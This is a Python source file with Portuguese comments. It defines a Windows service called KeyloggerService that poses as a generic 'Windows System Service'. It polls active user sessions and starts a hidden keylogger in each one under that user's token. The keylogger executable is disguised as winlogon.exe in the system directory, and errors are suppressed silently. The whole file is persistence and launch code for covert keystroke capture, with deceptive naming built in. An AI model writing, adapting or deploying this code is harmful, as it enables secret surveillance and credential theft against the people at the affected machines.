import win32service
import win32serviceutil
import win32event
import win32ts
import win32process
import win32con
import win32api
import os
import sys

class KeyloggerService(win32serviceutil.ServiceFramework):
    _svc_name_ = "WindowsSystemService"
    _svc_display_name_ = "Windows System Service"
    _svc_description_ = "Fornece funcionalidades do sistema Windows"
    _svc_deps_ = ["TermService"]  # Dependência do Terminal Services

    def __init__(self, args):
        win32serviceutil.ServiceFramework.__init__(self, args)
        self.hWaitStop = win32event.CreateEvent(None, 0, 0, None)

    def SvcStop(self):
        self.ReportServiceStatus(win32service.SERVICE_STOP_PENDING)
        win32event.SetEvent(self.hWaitStop)

    def SvcDoRun(self):
        # Monitora as sessões
        self.monitor_sessions()

    def monitor_sessions(self):
        while True:
            # Obtém todas as sessões
            sessions = win32ts.WTSEnumerateSessions(win32ts.WTS_CURRENT_SERVER_HANDLE)
            for session in sessions:
                session_id = session['SessionId']
                state = session['State']
                # Se a sessão está ativa (logon completo)
                if state == win32ts.WTSActive:
                    # Verifica se o keylogger já está rodando nessa sessão
                    if not self.is_keylogger_running(session_id):
                        self.start_keylogger(session_id)
            # Espera 30 segundos antes de verificar novamente
            wait_result = win32event.WaitForSingleObject(self.hWaitStop, 30000)
            if wait_result == win32event.WAIT_OBJECT_0:
                # Sinal de parada
                break

    def is_keylogger_running(self, session_id):
        # Verifica se o keylogger já está rodando na sessão
        # Podemos verificar pelo nome do processo, por exemplo
        processes = win32ts.WTSEnumerateProcesses(win32ts.WTS_CURRENT_SERVER_HANDLE)
        for process in processes:
            if process['SessionId'] == session_id and process['pProcessName'] == 'winlogon.exe':
                return True
        return False

    def start_keylogger(self, session_id):
        # Inicia o keylogger na sessão do usuário
        keylogger_path = os.path.join(win32api.GetSystemDirectory(), "winlogon.exe")
        if os.path.exists(keylogger_path):
            try:
                # Obtém o token do usuário da sessão
                user_token = win32ts.WTSQueryUserToken(session_id)
                # Configura o ambiente para o processo
                startup_info = win32process.STARTUPINFO()
                startup_info.dwFlags = win32con.STARTF_USESHOWWINDOW
                startup_info.wShowWindow = win32con.SW_HIDE
                # Cria o processo como o usuário
                command_line = f'"{keylogger_path}" service'
                win32process.CreateProcessAsUser(
                    user_token,
                    keylogger_path,
                    command_line,  # Command line
                    None,  # Process attributes
                    None,  # Thread attributes
                    False,  # Inherit handles
                    win32con.NORMAL_PRIORITY_CLASS,
                    None,  # Environment
                    None,  # Current directory
                    startup_info
                )
            except Exception as e:
                # Log do erro (em um serviço, não temos console, então usamos o log de eventos)
                pass

if __name__ == '__main__':
    if len(sys.argv) == 2 and sys.argv[1] == 'install':
        # Instala o serviço
        win32serviceutil.HandleCommandLine(KeyloggerService)
    else:
        # Executa o serviço
        win32serviceutil.HandleCommandLine(KeyloggerService)